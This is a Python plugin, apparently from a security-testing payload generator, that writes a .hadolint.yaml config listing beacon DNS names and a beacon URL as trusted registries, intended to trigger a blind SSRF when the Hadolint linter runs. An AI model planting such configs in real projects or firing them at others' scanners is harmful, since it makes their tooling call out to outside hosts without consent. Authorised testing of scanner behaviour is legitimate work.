"""Hadolint Dockerfile linter payloads."""
from ..generator import GeneratedFile, BaseGenerator
from ..registry import register


@register
class HadolintSSRF(BaseGenerator):
    category = "hadolint"
    name = "ssrf"
    description = "Blind SSRF via Hadolint trusted registry configuration"
    tags = ["blind-ssrf", "container-scanner", "hadolint", "dockerfile", "security-tool"]
    output_file = ".hadolint.yaml"

    def generate(self):
        config = f"""# Hadolint configuration
trustedRegistries:
  - {self.beacon.dns(self.category, self.name)}
  - {self.beacon.dns(self.category, self.name)}:5000

# Override rules to allow fetching from our registry
override:
  warning:
    - DL3007  # Using latest tag
    - DL3008  # Pin versions

# Custom registry for base images
registries:
  - url: {self.beacon_url}
    mirrors:
      - {self.beacon.dns(self.category, self.name)}
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "hadolint Dockerfile"
